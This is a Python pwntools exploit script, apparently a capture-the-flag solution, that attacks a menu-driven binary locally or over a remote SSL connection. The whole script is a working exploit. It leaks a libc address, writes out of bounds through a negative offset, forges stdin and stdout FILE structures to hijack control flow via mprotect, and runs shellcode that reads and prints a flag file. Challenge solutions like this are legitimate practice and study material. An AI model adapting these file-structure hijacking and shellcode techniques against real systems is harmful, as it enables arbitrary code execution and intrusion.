from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./pwn"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]), ssl=True)
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def add(offset, data):
    sa(b'>>', b'1')
    sla(b'offset:', str(offset).encode())
    sa(b'Content:', data)

def show():
    sa(b'>>', b'2')

def main():
    show()
    libc.address = int.from_bytes(chall.recv(6), 'little') - 0x292e50
    log.info(f"Leaked libc address {hex(libc.address)}")
    payload = b'\x00' * 0x20
    buf = libc.address + 0x293588
    shellcode_addr = libc.address + 0x2923f8
    stdin_file = flat(
        p(0x49),
        p(buf - 1),
        p(buf),
        p(libc.sym['__stdio_close']),
        p(0) * 4,
        p(shellcode_addr),
        p(0),
        p(libc.sym['__stdio_seek']),
        p(0) * 6,
        p(-1),
        p(-1 & 0xffffffff),
        p(0) * 4,
        p(buf),
        p(0),
        p(7),
        p(0) * 6
    )
    stdout_file = flat(
        p(0x45),
        p(0) * 2,
        p(libc.sym['__stdio_close']),
        p(libc.sym['environ']),
        p(libc.sym['environ'] - 11),
        p(0),
        p(0),
        p(0),
        p(libc.sym['mprotect']),
        p(libc.sym['__stdio_seek']),
        p(0) * 5,
        p(1),
        p(0),
        p(0),
        p(-1 & 0xffffffff),
        p(0) * 11
    )
    payload += stdin_file + stdout_file
    payload += asm(shellcraft.open("flag", 0) + shellcraft.read("rax", libc.address + 0x293800, 0x100) + shellcraft.write(1, libc.address + 0x293800, 0x100))
    add(-0x31e0, payload)
    check()

if __name__ == "__main__":
    main()
